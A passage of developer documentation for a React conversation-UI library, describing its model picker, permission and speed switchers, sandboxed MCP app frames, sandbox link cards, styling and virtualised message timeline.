- **One press is one step.** A key held down goes on repeating where the keyboard went, so the row,
  the group, the way back, Open parent and the strip's button ignore a repeated Enter or Space
  (`heldKeys.ts`), and the composer sends and picks nothing on a repeated Enter. The second press of
  a double-click lands on what took the first one's place (Send, where Open parent was), so the
  stage drops it there (`SubagentStage`).
- **Everything in it is untrusted**: titles, progress, answers and model names are text with no
  character that does not show (`cleanLabel`), isolated from the text around them
  (`unicode-bidi`), and only the task and the thread are Markdown.
- **For an app's own list**: `SubagentAvatar` carries the root class, so it may be drawn anywhere,
  and `SubagentElapsed`, `subagentStatusWord` and `isSubagentActive` go with it.

## The model picker

`modelPicker/ModelPicker.tsx`, which an app puts in the composer's bottom row
(`controls`): a chip naming the model the next message runs on (its provider's
mark, its short name and its thinking level, "Opus 5.5 High", then a bolt
while it runs fast and a workflow glyph while Ultracode is on), which opens a
panel above it, laid out as t3's chat has it, held by the chip's right edge
(`align="end"`): the chip sits at its row's end and grows leftwards as a pick
changes what it says, so the panel stays where it is. It does no I/O and keeps nothing:
the app hands in what the host offers and what the thread runs on, and is told
what the person picks.

```tsx
<ModelPicker
  providers={[threadProvider]}      // the host's ServerProvider: the thread's own only
  selection={picked ?? thread.modelSelection}
  onSelectionChange={setPicked}     // then modelSelection={picked} on the composer
  favourites={favourites}           // the app keeps them
  onFavouritesChange={keepFavourites}
  runtimeMode={thread.runtimeMode}  // beside the chip
  onRuntimeModeChange={setMode}     // optional: the permissions switcher (below)
  shortcutModifier="⌘"              // or "Ctrl+": how the shortcuts are written
/>
```

- **A session keeps its harness**, so an app offers the thread's own provider
  instance alone (`providers`). The host refuses a model of another instance
  (`@consola/host`'s `otherInstanceNamed`), and t3's own picker locks every
  other provider on a thread. The rail still draws Favourites and one button
  per provider given, so it reads as t3's and grows if more are ever offered.
- **The list**: a search box, then the provider's models (an older one,
  `isLegacy`, only while it is the one picked), each its provider's mark, its
  name, a check on the one picked, a star, and `⌘1`…`⌘9` on the first nine. A
  search looks across every provider given, word by word, in a model's name,
  short name and slug (`matchesSearch`). The search box keeps the keyboard
  (`role="combobox"`, the rows its `aria-activedescendant`): Up and Down move,
  Enter picks. `⌘` or Ctrl with a digit picks wherever the keyboard is in the
  panel, and the panel stops the key there (`preventDefault`,
  `stopPropagation`), so an app's own chord on it (the desktop's workspaces,
  on `window`) does not fire too; closed, the chord is the app's again.
- **Thinking Level**: the model's reasoning option (an option descriptor of
  harness-core's whose id `conversation-client` reads as reasoning,
  `REASONING_OPTION_IDS`, or one an agent marks `role: 'reasoning'`), its
  choices less those a prompt injects, a check on the one the selection names,
  else the model's default (`thinkingLevelsOf`). A model that offers none has
  no column, unless it offers Ultracode (below). The level goes out as the
  selection's `options`. A pick of another model keeps each option the new
  model offers with the same value (`withModel`), so the level stays where the
  person left it when it can. The chip names no level for a choice of
  `default`, which sends none and lets the CLI pick.
- **What a pick does to the keyboard**: a model that has levels moves it to
  them; a level, or a model with none, closes the panel and gives it back to
  the chip, as Escape does. Each opening starts from the picked model, its
  search empty.
- **Ultracode** sits in the Thinking Level column, under the levels after a
  divider, as the Claude app's Effort menu has it: its name (with
  the workflow glyph the picker's chip shows for it) on the left and a Radix
  Themes `Switch` (`role="switch"`, named "Ultracode" by its label) on the
  right, the whole row its label, so a press anywhere on it toggles it; then a
  muted line of what it does with "Learn more ↗" on its CLI's page
  (`ultracodeWords`, "The speed" below for where the words come from), which
  opens apart. It is independent of the level: a press sets it on the
  selection and leaves the panel open, the level as it was, and a level picked
  after keeps it. The keyboard reaches it by Tab from the levels, which stay
  one stop whose Up and Down move among the levels alone, then its link; Space
  or Enter toggles it. A model with Ultracode and no levels has the column for
  it alone, under the model's name with no Thinking Level heading; picking
  such a model still closes the panel, as for any model with no levels. The
  switch describes itself by the words (`aria-describedby`).
- **The speed** sits in the panel's foot, where t3's chat puts it (its
  `ComposerPickerFooter`; t3 had `UltracodeControl` there too, which Consola
  draws under the levels instead), as a chip that opens a switcher of its own,
  drawn as the access mode's is ("The speed" below). t3 never draws the speed
  or Ultracode in the composer's row, at any width: the row has the picker's
  chip, which says them with a bolt (an echoed one for Ultrafast) and a
  workflow glyph, and in its name for a screen reader ("Fast mode on",
  "Ultracode on", as t3 words them). They are read from the model's option
  descriptors by id, as t3's `splitSpeed` reads them, never from a driver
  (`modelModesOf`): a `serviceTier` select (Codex's tiers, and those a Pi
  provider advertises) or else a `fastMode` boolean (Claude's Fast mode, as
  "Standard" and "Fast") is the speed, a bolt on a choice labelled Fast and an
  echoed one on Ultrafast; an `ultracode` boolean is Ultracode. Any harness
  that declares one of those ids gets the control; a model that declares no
  speed (one with Ultracode alone included) has no foot. A press on either sets
  the option on the selection (`withOption`, off as `false`, never left out,
  so a thread that ran fast, or with Ultracode, stops). The options go out
  with the next message's `modelSelection`, as the level does, and stay on the
  thread with it; `withModel` keeps them across a model that offers them too.
  Ultracode a thread still holds as a Claude level (`effort: ultracode`, the
  catalog before `withUltracodeToggle`) reads as on, through harness-core's
  `withLegacyUltracodeEffort`.
- **The access mode** (`RuntimeMode`) is beside the chip, in the composer's row,
  so it is always in sight ("The access mode" below).
- **Favourites** are the app's to keep (`favourites`, `onFavouritesChange`),
  by a model's driver and slug (`ModelFavourite`), so a star holds in every
  session of that harness; `modelFavouritesOf` reads them back from an app's
  storage defensively. Without `onFavouritesChange` no star is drawn. A row's
  star answers the pointer (the search box holds the keyboard).
- **Marks**: Claude's asterisk, OpenAI's mark for Codex and Antigravity's arch,
  as the desktop draws a harness (`marks.tsx`), any other harness's own icon
  from its browser side (`conversation-client`'s `provider-clients`), else the
  first letter of its name. A model's short name is harness-core's
  `modelShortName` over its harness's families (`shortNameOf`).
- **Where the model is not the person's** (a factory's agent run, whose agents
  run on the models their files set) the app puts `ModelLabel` in `controls`
  instead: the mark, the short name and where it is set ("set in
  agents/orchestrator/agent.md"), with nothing to press, no speed or
  Ultracode, and sends no `modelSelection`.
- The panel is a Radix Themes `Popover`, drawn in a portal, outside the
  conversation: its content carries the root class itself
  (`.consola-conversation.cui-model-popover`), and Radix Themes puts the page's
  theme on it. The pure part is `modelPicker/models.ts`.

## The access mode

`modelPicker/PermissionsControl.tsx`, drawn by the model picker beside its chip,
in the composer's row, so the mode is always in sight and not only while the
picker's panel is open (t3 put its `PermissionsMenu` in the panel's foot): what the thread may do unasked. The words are t3's
(`modelPicker/permissions.ts`, `RUNTIME_MODE_WORDS`): Supervised
(`approval-required`, a lock), Auto-accept edits (a pen), Auto (a shield with a
check) and Full access (a shield struck through).

- **Said, or offered.** Without `onRuntimeModeChange` the mode is said, with
  what it lets the agent do for a screen reader, and nothing is pressed (a
  cloud session: its host offers no change). With it, it is a chip (the
  mode's glyph, its name and a chevron up, named "Permissions: <mode>") that
  opens a panel above it: "Permissions", a Radix Themes `SegmentedControl` of
  the modes offered, one glyph each, named for a screen reader and described
  by what it does, the thread's mode filled; then the name and words of the
  mode the keyboard or the pointer is on, else the thread's (two lines kept, so
  the panel does not move), and when a change applies (`RUNTIME_MODE_TIMING`:
  from the next message, "@consola/host", "The host never moves a thread's
  access mode").
- **The modes offered** are the thread's provider's (`supportedRuntimeModes`,
  on the `ModelPickerProvider` the app hands in; none listed offers every mode,
  as t3 reads it: `runtimeModesOffered`). A thread in a mode its harness does
  not offer is named as it holds it, fills no segment, and the panel says the
  harness runs it as Supervised (`runtimeModeNote`), as t3's runtime policy
  does; never another mode in its place.
- **A press changes it; the keyboard only looks.** The arrows move the keyboard
  between the segments (Radix's roving focus) and show that mode's words; a
  press, or Enter or Space, sends the change (`onRuntimeModeChange`, which the
  app runs as `conversation-client`'s `set-runtime-mode` through its runner).
  One at a time: while it is on its way every segment says so
  (`aria-disabled`, `aria-busy` on the group) and takes no press. Once the host
  took it the panel closes and the keyboard goes back to the chip, whose name
  follows the thread's projection; a refusal is said in the host's words
  (`refusalText`, as the composer says one) under it, and the panel stays.
  Escape closes it, the keyboard back on the chip.
- The panel is a Radix Themes `Popover` of its own, drawn in a portal: its content carries the root class
  (`.consola-conversation.cui-permissions-popover`).

## The speed

`modelPicker/SpeedControl.tsx`, in the model picker's foot, with
its words and pages in `modelPicker/modes.ts`: a model's speed,
drawn the way the access mode's chip is ("The access mode" above). t3's chat drew it
as a control in its foot; this puts it behind a chip with what each speed does. Ultracode is not here: it sits in the
Thinking Level column ("The model picker" above), as the Claude app's Effort
menu has it, with its words and page from the same `modes.ts`.

- **The chip** names the speed chosen, its glyph (a ring for Standard, or for
  any tier that is not a fast one, a bolt for Fast, a bolt and its echo for
  Ultrafast) and its name, and a chevron up, never Ultracode. It is named for a
  screen reader by the heading and the speed (`speedChipName`: "Speed: Fast").
  Only a model that offers a speed has it.
- **The panel** opens above it: the heading, "Speed", which names the panel
  and its Radix Themes `SegmentedControl` (`role="radiogroup"`) of the model's
  speeds, a glyph and a short name each, each named and described by what it
  does for a screen reader; then the name and words of the speed the keyboard
  or the pointer is on, else the chosen one's, with "Learn more ↗" after them;
  and when a change applies (`MODES_TIMING`: from the next message, which
  carries the options in its model selection). Every speed's words are laid in
  one grid cell, the shown one alone visible, so the panel is as tall as the
  longest and never moves as they change, two lines kept at least, as the
  permissions switcher keeps them.
- **A press changes it; the keyboard only looks.** Opened, the keyboard is on
  the chosen speed (Radix's popover moves it in, as the permissions
  switcher's); the arrows move between the speeds (Radix's roving focus) and
  show that speed's words; a press, Enter or Space sets it and closes the
  panel, the keyboard back on its chip and the picker's panel still open, as
  the permissions switcher closes once the host took its change. Nothing goes
  to a host, since a change is the picker's selection alone, so nothing is
  ever on its way and the panel closes at once. A press on the chosen speed
  closes it too, and sends nothing. Escape, or a press outside it (the
  picker's own panel included), closes it the same way, nothing changed. It
  takes the keyboard on no other occasion.
- **The words stay with what was looked at.** The pointer leaving a speed
  keeps its words until it is on another speed or leaves the panel, and the
  keyboard leaving one for its "Learn more" keeps them, so the link reached is
  that speed's: Tab goes from the speed the keyboard is on to its link; the
  pointer reaches any speed's.
- **What it says** (`modes.ts`), as the Ultracode row under the levels does,
  is a harness's own words first (each of Codex's tiers as its harness lists
  them, from Codex's catalog, but Fast and Ultrafast in
  `@consola/harness-codex`'s `SERVICE_TIER_DESCRIPTIONS`, so both say what
  they use in the speed page's word: Fast the page's own "1.5x speed, more
  usage." where the catalog says "increased usage", Ultrafast OpenAI's
  sentence with that word, "The fastest available responses for
  latency-sensitive work, with more usage."; Pi's from the provider that
  advertises them),
  else its CLI's docs
  (`MODE_DOCS`), each sentence taken from the page "Learn more" opens, checked
  on 2026-12-01: Claude Code's fast mode page for
  Standard and Fast, its dynamic workflows page at "Let Claude decide with
  ultracode" for Ultracode, and Codex's "Fast and Ultrafast modes" for its
  Standard, Fast and Ultrafast, at their sections (`developers.openai.com/codex/speed`
  answers with a permanent redirect to its `learn.chatgpt.com` address, which
  is the one linked). The docs are keyed by the harness's driver and the
  option, since a page describes its own product: Pi's `serviceTier` gets none
  of Codex's words or pages, whatever its tiers' ids. An option no harness
  describes and no page covers shows its name alone (Pi's Standard), and one
  no page covers has no link (Pi's tiers, Codex's Flex). Check the pages again
  when a CLI renames or reprices an option.
- **Learn more**, here and on the Ultracode row, opens apart from the page
  (`target="_blank" rel="noopener noreferrer"`, which the boundary test
  checks), its address its title, named "Learn more about <option>". In the
  desktop, main hands every http or https `window.open` of a window to the
  system browser (`shell.openExternal` in `setWindowOpenHandler`,
  `window-manager.ts`) and opens no Electron window, and `will-navigate` keeps
  the window on its own page, so the renderer's hash route is never replaced;
  in cloud-web the browser opens a tab.
- The panel is a Radix Themes `Popover` of its own, nested in the picker's,
  drawn in a portal: its content carries the root class
  (`.consola-conversation.cui-speed-popover`).

## MCP apps

An MCP tool can point at a `ui://` document (the MCP Apps extension). Claude's
and Codex's harnesses read it through the CLI's own MCP connection, the
orchestration saves it with the tool's content security policy written in
(`McpAppSnapshot`), and the view draws it where the tool's row would be
(`apps/McpAppFrame.tsx`, `McpAppView`). An app is third-party HTML in
Consola's window, and it can show text someone else wrote.

```tsx
<ConversationTimeline
  projection={projection}
  appHost={{
    documentUrl: (app) => appDocumentAddressOf(sessionId, app.attachmentId),
    run: (command) => runtime.runPromise(conversation.command(mcpAppCommand(command))),
    pageOrigin: window.location.origin,
    openLink: (url) => {  // optional: without it, apps open no link
      if (!navigator.userActivation.isActive) throw new Error('Links open only from a click in the app.');
      window.open(url, '_blank', 'noopener,noreferrer');
    },
  }}
/>
```

- **Where the document comes from** is the embedding app's (`ConversationAppHost`,
  `apps/appHost.ts`): desktop main's protocol or the session gateway's app
  origin, which answer every saved document with
  `@consola/conversation/mcpApp`'s `mcpAppDocumentResponse` (the bridge's
  bootstraps, the frame's sandbox and the tool's policy as headers). The view
  draws only an absolute address on another origin than the page's and none of
  the schemes that would hand the frame the page's own (`javascript:`,
  `data:`, `blob:`, `about:`, `file:`: `appDocumentAddress`); anything else,
  or no address, is the plain tool row. The address is asked once each time
  an app's frame opens, and again, by a row that shows no app (still asking,
  or a plain row for want of a document), when the embedding app hands in a
  new host: cloud-web makes one once an ended session's record is sealed, so
  the apps of a chat kept across the end draw without a reload. An app drawn
  is never reloaded for a new host.
- **The frame** is `sandbox="allow-scripts allow-forms"`
  (`MCP_APP_FRAME_SANDBOX`), never `allow-same-origin`: its document's origin
  is opaque, so it reads none of the page's cookies, storage or DOM, and it
  cannot navigate the page, open a popup or download. No permission is
  delegated (`allow=""`), and the app is told it has none. It is drawn from
  `src`, never `srcdoc`.
- **Messages** go through `conversation-client`'s link and bridge
  (`mcp-apps/document-link`, `mcp-apps`): a message counts only when its
  `source` is the frame's own window, and only over the private port the
  frame's first document handed over, which every answer goes over too; a
  message over the bridge's 256 KiB is refused. The app is stopped once that
  first document leaves its page: when it says so over its port as it goes
  (its bootstrap's `pagehide`), when a second document loads, and when, after
  any load, it does not answer within `DOCUMENT_CHECK_MS` (2 s), since it can
  hold its own load open and leave before it, so that the only load is the
  next document's.
- **Requests are data.** The frame names each as `conversation-client`'s
  `McpAppCommand` (`tool-info`, `call-tool`, `read-resource`,
  `update-model-context`, `send-message`, and `drawn-call`: the row that drew
  the app read whole once its tool has ended, since the thread's projection
  leaves the tool's result out, which the frame hands the app; the frame keeps
  the call as last known and hands it to its bridge as the bridge is made, since
  the bridge is made only once the document's address comes, which can be after
  the result), imported as a
  type, and the app's
  runner runs it with `mcpAppCommand`, as the composer's commands run. The host
  serves only an app of its session's thread, reaches only that app's own
  server, and refuses tools hidden from it (`@consola/host`'s `AGENTS.md`).
- **The person decides what writes.** A tool call asks `tool-info` first: one
  the app may not call is refused unasked, one its server marks read-only
  runs, and every other asks the person, naming the tool and showing its
  arguments (`decideMcpAppToolCall`). A message the app asks to send asks too,
  and is sent as the app's (`sendAppMessage`: `context.app`, queued, never a
  command), which the model reads after a line naming the app, fenced in an
  `<mcp_app_message>` block and quoted (`withMessageSenderNote`,
  `quoteMcpAppText`), so the app's words can neither end the block nor pose as
  Consola's note or the person's. What the app
  tells the model as context runs unasked: the host keeps it as the app's, and
  every provider gets it after a line naming the app, quoted
  (`mcpAppModelContextText`), inside the tag it wraps an app's context in.
- **A link opens only from a click in the app**, as t3's chat has it, and asks
  the person nothing (`ui/open-link`, an http or https address, which the
  bridge checks). The view hands it to the app host's `openLink` only while
  the app's frame holds the page's focus (`ownerDocument.activeElement`), so
  only right after the person clicked in it; otherwise it refuses in t3's
  words, "Links open only from a click in the app." (`LINK_NEEDS_A_CLICK`). The
  view may not read `navigator`, so the other half of t3's check is the app
  host's: it opens the link apart from the page only while the page holds the
  transient user activation that click gave (`navigator.userActivation.isActive`,
  which a click in the frame gives the page too), and throws otherwise; the
  app is refused in the thrown error's words. Without `openLink`, "Links
  cannot be opened here."
- **A question cannot be answered by a press the app timed** (clickjacking):
  it is drawn over the frame, covering it whole, and the frame neither moves nor
  resizes while it is open (a height the app asks for meanwhile is applied
  once it is answered), so the timeline, which keeps to its end, never moves the
  question under the pointer; the frame is `inert` while it is open; its yes stays disabled
  for `ASK_ARMING_MS` (700 ms) once drawn and then takes only a press that
  began on it, or the keyboard; one question at a time, another while one
  waits refused, and none sooner than `ASK_COOLDOWN_MS` (a second) after the
  last was answered.
- **What it does not do yet**: full screen and other display modes (an app
  stays inline), downloads (not offered), the host's style variables, and
  keeping an app across a row the list stops drawing (scrolled far away, the
  frame is dropped and drawn again when it comes back, reloading the app).

## Sandbox links

In a cloud session the agent can ask for a link to a server it runs in its
sandbox (a dev server, a preview) with Consola's `consola_sandbox_link` tool.
The view draws Consola's own card in that tool's row's place
(`links/SandboxLinkCard.tsx`), not an MCP app's frame: a live cloud
session draws no app (its documents are served only once its record is
sealed), and the card shows facts the sandbox cannot be trusted with and offers
a choice only the person may make.

```tsx
<ConversationTimeline
  projection={projection}
  sandboxLinks={{
    links,  // SandboxLinkFacts[] as the app read them; undefined until the first read
    openHref: (port) => `${origin}/#/links/${sessionId}/${port}`,  // the app's own page
    setScope: (port, scope) => api.setScope(sessionId, port, scope).then(readAgain),
  }}
/>
```

- **The row gives the port and nothing else.** `@consola/conversation`'s
  `sandboxLinkPortOf` finds the tool's row (`mcp__t3-code__consola_sandbox_link`
  as Claude names it, `t3-code.consola_sandbox_link` and its `-direct` server as
  Codex does) and reads its input's port. An agent can write any row, so the
  card draws nothing of its output: the link's address, who may open it, when
  it ends and whether it ended are the app's (`ConversationSandboxLinks.links`,
  `SandboxLinkFacts`), read from its own server. A port with no facts says it
  is waiting while the app has not read the links or the row runs, and then
  that no link has been made for it. A failed call is its plain row, and so is
  the tool without `sandboxLinks`.
- **The address is text**, never a link to it. Open is the app's own page
  (`openHref`), which asks the server for the link's address when the person
  opens it, so no address that carries a grant is ever in the page; it is
  drawn only for an absolute http or https address with no credentials, or a
  `#/` route of the page (`openHrefAllowed`), and opens apart
  (`target="_blank" rel="noopener noreferrer"`). An ended link has no Open.
- **Who may open it is the person's choice.** For the session's own person
  (`canShare`) while the link is open, "Share with your workspace" asks first,
  in place (a `fieldset` saying everyone in the workspace will be able to open
  the port's link until the session ends): the keyboard goes to Cancel as the
  question opens, never to its yes, and Share stays disabled for
  `SANDBOX_LINK_ARMING_MS` (700 ms) once drawn, then takes only a press that
  began on it, or the keyboard, as an app's question does. A shared link has
  "Only me", which narrows it at once. `setScope` sends the choice; the card
  shows the change once the app has read the links again, never before. One
  change at a time (`aria-disabled` while it is on its way), and a refusal is
  said in words under the control.

## The look

`src/styles.css`, every rule scoped to `.consola-conversation` (the root the
timeline draws), with Radix Themes' tokens only (`--gray-*`, `--accent-*`,
`--space-*`, `--radius-*`, `--font-size-*`, `--code-font-family`), so it
follows the page's theme. Status chips are Radix `Badge`s.

- The composer's root is `.consola-conversation.cui-composer`, as tall as what
  it holds, on the page's own background (no fill, no border of its own: the
  app's wrapper adds neither). Its parts are wider than the timeline's
  items (`--cui-composer-width`: the items' `--cui-content-width`, 52rem, plus
  twice `--space-8`, 96px at the apps' scaling) and centred under them, in the
  rows' own gutter (`--space-4`), so the box stands 48px out past the messages
  on either side. In a pane narrower than both caps, both fill it. The line of
  an ended conversation has no box, so it keeps the items' width.
- The message box is a card (`.cui-composer-card`) that blends with the page,
  as the desktop's settings buttons do: a faint lift off it (`--gray-a2`,
  drawn inside the outline only, `background-clip: padding-box`) with a
  `--gray-a4` outline and no shadow, its corners `--radius-6` (16px at the
  apps' radius, none for a theme of radius "none"). The text is borderless and
  transparent inside it;
  the card shows the keyboard in the text by darkening its outline
  (`--gray-a7`, no ring, as t3's card does), so the text draws no outline of
  its own. The text grows with what is typed
  (`field-sizing: content`) from two lines to `40vh`.
- The card's buttons are Radix `IconButton`s, 32px and round: Send and Queue
  solid in the accent, Stop solid red, Attach a grey ghost. Radix draws a
  dimmed solid button (`data-disabled`) with no outline, so the box gives the
  keyboard's outline back to its buttons.
- Inside `.radix-themes`, a theme of radius "none" makes `var(--radius-full)`
  0px, so a pill gives its radius literally (`9999px`).
- Radix's `--accent-contrast` is text on an accent fill; links use
  `--accent-11`. Each app sets what the accent takes (near-black on cyan, where
  white scores only 3:1) and `--focus-8` in its own theme, so no rule here
  names a colour for either.
- The elements the allowlist lets through have styles here (`details`, `kbd`,
  `sub`/`sup`, `picture`, tables, task lists): the guide of the chat this
  replaced (`agent-ui`) assumed t3 drew no raw HTML, so it styled none of them.
- The usage-limit strip (`.cui-usage-limit`) is a tab on the card: inset
  `--space-4` on either side, its top corners `--radius-5`, no bottom border,
  tucked 1px under the card's top edge so the card's own outline is the seam,
  on a dim amber over a dark page (`--amber-a2`, a `--amber-a4` outline) and a
  warm grey over a light one (`--sand-a2`, a `--sand-a4` outline), where that
  amber reads yellow, its gauge `--amber-11` in both, its title `--gray-12`,
  its words `--gray-11` and its countdown `--gray-10` in tabular figures, all
  at `--font-size-1`. It tells the appearances apart with `light-dark()`,
  which follows the page's `color-scheme`: Radix Themes sets that on the root
  from its root theme's appearance, so the rule names no element outside the
  view (a theme nested in another appearance would get the page's tint).
- The work log's lines (`.cui-log-*`, the last block of the stylesheet) are
  26px, a 16px icon 8px before the words, `--gray-11` on the page, the whole
  line a button with `--gray-a2` under the pointer. What a line opens starts
  under its words, 24px in. The time and nothing else appears on hover or with
  the keyboard on the line. A failed step's icon and `exit 1` are `--red-11`.
  The label keeps its room and what follows it is cut first. The current
  step's words shimmer, or are plain `--gray-12` with
  `prefers-reduced-motion`.
- A subagent's row (`.cui-agent-*`, the last block) stands its 24px avatar on the
  log's icon column, its words where a log line's start (24px in) and its arrow
  on their column; its own background reaches 12px out on either side, or as far
  as a scrollbar leaves of the rows' gutter (`--cui-agent-out`), and the
  box of a group as far, so the avatars, times and arrows of a group and its
  rows are one column each. The ring is 1.5px, `--accent-9` while it works,
  over a `--gray-a5` track. Where a badge or the next avatar meets one, a mask
  takes a bite out of it, so it reads on any background. Nothing in it moves
  with `prefers-reduced-motion`, and it uses the system's colours where they
  are forced.
- The checkout strip (`.cui-checkout`) sits under the box in its inset, at
  `--font-size-1` in `--gray-11`, what a choice works on in `--gray-10`; its
  chips are drawn as the access mode's chip is (ghost, 26px, `--gray-a3` under
  the pointer or while open), and it wraps on a narrow pane, a long name cut
  short. Its base panel (`.consola-conversation.cui-checkout-popover`, a
  portal of its own) is the model picker's search row over rows a model row's
  height, 320px wide.
- The worktree setup card (`.cui-worktree-setup`) is a card of its own above
  the box, `--space-2` over it, outlined all round with every corner
  `--radius-4`, never shrunk by its column (`flex: none`), in the box's own
  greys (`--gray-a2`, a `--gray-a4` outline); only its marks carry a colour (the worktree and the
  stage under way `--accent-11`, a failure's cross `--red-11`, a warning
  `--amber-11`), the branch in the code font.
- Twenty `@keyframes` (`cui-pulse`, a streaming answer's dot and a running turn's
  bar, `cui-landed`, the message the position rail went to, `cui-fade-in`,
  the lightbox opening and the shape of messages coming in,
  `cui-placeholder-rise` and `cui-placeholder-light`, that shape's rows rising
  in and the light passing along its lines, `cui-limit-in` and `cui-gauge-settle`, the
  usage-limit strip coming in, `cui-log-shimmer`, the current step's words,
  `cui-log-ring`, the ring of what runs, `cui-keyhole-breath`, a sign-in the
  browser has, `cui-queued-in` and `cui-queued-rise`, a queued message coming in
  and on its way, the subagents' `cui-agent-turn`, `-badge`, `-check`,
  `-now-in`, `-now-out`, `-lit` and `-enter`, and `cui-spin`, a worktree
  setup's stage under way) and one registered property (`--cui-agent-bite`)
  are page-global, as they all are; they are prefixed so no page's own
  collides.
- The queue (`.cui-composer-queue`) is a tab on the card too, with the card's
  own lift and outline, inset and tucked as the strip is; over a strip it stands
  by itself. Its rows are 32px, a hairline between them: the message's place
  ("Next", then 2, 3, hidden from a screen reader, which the list tells), its
  text (`--gray-12`, two lines at most), Send now as a soft pill, in the accent
  on the first row alone, and Remove as a 24px cross. A held queue alone has a
  heading. A row rises in as it queues
  (`cui-queued-in`), Send now's arrow lifts under the pointer or the keyboard,
  and a message on its way keeps an arrow rising (`cui-queued-rise`), none of it
  with `prefers-reduced-motion`. The tooltips write the shortcuts with the keys
  the app names (`keys`), or both where it names none.
- Attachments, in the composer's card and in a message, are 64px tall
  (`--cui-attachment-size`), in pixels, never rems: a thumbnail cover-fitted
  in its square, `--radius-4` (8px at the apps' radius) with a `--gray-a5`
  outline, a file's tile as tall with the same outline. The ×, the
  magnifier's dimming and the lightbox use Radix's black and white alphas
  (`--black-a*`, `--white-a*`), which no theme changes: they read the same on
  a light page and a dark one, as a photo viewer's controls do.
- The lightbox's content is near-black (`--black-a10` over Radix's own
  overlay, about 88%), its image at most the window less room for the
  controls and the caption, its controls white. It sets
  `-webkit-app-region: no-drag`, so over the desktop's title bar its
  controls take the press, not the window's drag.
- The drop area's root (`.consola-conversation.cui-drop-area`) is the app's
  element, a column: it keeps the app's own type and colour for the lines the
  app draws in it. Its outline is 2px dashed in `--accent-9`, inset
  `--space-1`, `--radius-5`; the composer's pill is a 9999px pill on the card's
  own fill, veiling what the card holds.
- The speed's chip (`.cui-speed-chip`, in the model picker's foot) and the
  access mode's (beside the picker's chip) are drawn alike: ghost, 26px,
  `--gray-11`, on `--gray-a3` under the pointer or while open. The picker's own chip draws its bolt and workflow
  glyph at 12px in `--gray-11`, as its level's words.
- The Ultracode row (`.cui-model-ultracode`) sits under the levels after a
  1px `--gray-a4` divider inset as a level's row is, its row a level's height
  (32px, `--gray-a3` under the pointer), its name `--gray-12` with the
  workflow glyph at 12px in `--gray-11`, Radix's small `Switch` on the right;
  its words `--gray-11` at `--font-size-1`, "Learn more" `--accent-11`. The
  levels take the height they need (a long list scrolls), so it sits right
  under them. The column keeps its own width with it (as wide as its heading,
  its least, 184px, for Opus 5.5): the words wrap within it and never widen
  it, and Claude's ("Plans workflows; uses more tokens.") keep to two lines
  there with their link.
- The speed switcher's speeds are Radix's small segmented control
  (`size="1"`), equal segments that narrow and cut their names short rather
  than scroll sideways in a narrow window; "Learn more" is `--accent-11`. Its
  panel is 288px, as the permissions switcher's, or as wide as its speeds need
  (Codex's three); its words wrap within that width and never widen it.
- A web link's menu (`.cui-link-menu`) is Radix's context menu, `size="2"`,
  soft and grey: its rows a model row's height (32px), `--gray-a4` under the
  pointer or the keyboard, at least 200px wide, on the lightbox's layer.
- The model picker's panel, the permissions switcher's and the speed
  switcher's are drawn in a portal, so each carries `.consola-conversation`
  itself (`.cui-model-popover`, `.cui-permissions-popover`,
  `.cui-speed-popover`, `height: auto`). Its
  sizes are pixels, as Radix's text sizes are, never rems: the desktop sets
  its root to 14px, which would narrow the columns and leave the text as
  wide. One rule runs across it under the search row (the rail's under
  Favourites sits on it), a provider's button is a model row's height and
  level with the first, and the levels' column is as wide as its heading on
  one line. A
  provider's mark keeps its brand's colour (Claude's, Antigravity's), as the
  desktop draws a harness: the one literal colour beside Radix's tokens.

## The list

`timeline/ConversationTimeline.tsx` draws only the rows near the view
(`@tanstack/react-virtual`, each row measured as it draws, `OVERSCAN_ROWS`
beyond each edge), so a long conversation scrolls without drawing every row.

- It opens at the end, and follows the end while the person is there
  (`FOLLOW_SLACK_PX`): a new item, an answer that grows as it streams, or the
  view itself getting shorter or taller (a resize, a panel, a growing
  composer: a `ResizeObserver` on the list) keeps the last line in view.
  Only a move towards the start, from where the view last was (a scroll
  event's, or where keeping the end left it), leaves the end: a frame
  dispatches its scroll events before its resize observations, so one queued
  before the view got shorter finds it short of the end, unmoved, before the
  observer has kept the end, and taking that for the person would stop
  following.
  Scrolled up, it stays where the person is and offers "Jump to the latest",
  which never takes the keyboard by itself; pressing it moves the keyboard to
  the list as the button goes.
- For a screen reader it is a list (`<ul>`, each row an `<li>` with its place
  in the whole, `aria-posinset`/`aria-setsize`) in a labelled region, never a
  live region, since rows are drawn and dropped as it scrolls. A polite live
  region beside it announces a summary of each item that arrives
  (`timeline/announce.ts`: its kind in words, and its title when short), never
  its text, and nothing of what the first projection held.
- It says where the thread stands: loading, reconnecting, or what the host
  said when it refused the thread; and "Nothing has been said yet." for an
  empty one. Each stands in the items' own column and type, so nothing moves
  sideways as the items come. While it loads with nothing to show, the shape
  of a message and its answer stands in the line's place
  (`MessagesPlaceholder`), and the line is a screen reader's alone
  (`cui-visually-hidden`), the shape hidden from it: the person's bubble at
  the right with two lines in it, then the answer's first step (an icon and
  its words) and a paragraph, each line a bone as thin as a line of text, at
  a line's pitch. It is drawn only after 300 ms, so a conversation that loads
  fast never flashes it; it rises in, the bubble then the answer, and a light
  passes along its bones one after the other from the bubble down, then
  rests before the next pass (`cui-placeholder-light`: one band, as wide on
  every bone and moved by the same lengths, so it passes the lines at one
  speed whatever their widths). With `prefers-reduced-motion` it simply
  appears, still; where colours are forced, an outline keeps its shape. The
  dev page draws it (`?view=loading`).
- **The position rail** (`timeline/PositionRail.tsx`, its marks from the pure
  `timeline/positions.ts`) behaves as t3's timeline minimap: it stands in the
  left margin once there are two messages, a bar per message of the person's
  (neighbours share one where the rail is too short). `positionMarks(rows,
  entries)` finds a message by the entry that draws it (its row's key), never
  by an item's index; a turn's size and answer come from the rows, so they are
  the same whatever is folded or hidden. Pointing previews the message
  and its turn's last answer, as plain text; a press goes there, leaving
  `JUMP_OFFSET_PX` above it and never taking the keyboard; Previous and Next
  turn stand above and below. With the keyboard the arrows, Home and End
  preview, Enter or Space goes, Escape dismisses. With under 48px of margin
  it shows only under the pointer or with the keyboard, in the rows' gutter;
  without a fine pointer, never. It keeps clear of what a row draws past its
  column (a line's hover, an answer's copy button). The look is Consola's: a
  bar is longer the more its turn holds (a log scale), bars swell near the
  pointer, the bars of the turns in view are lit, and the message gone to is
  ringed for a moment. A running turn's bar pulses in the accent: the latest
  message's while the list says "Working for", so between two steps too, and
  any turn's with a step or a subagent under way; none in a stored record.
- **Where a jump leaves the view is kept.** It leaves the end as the person's
  own scroll does, and short of the end by less than `FOLLOW_SLACK_PX` it does
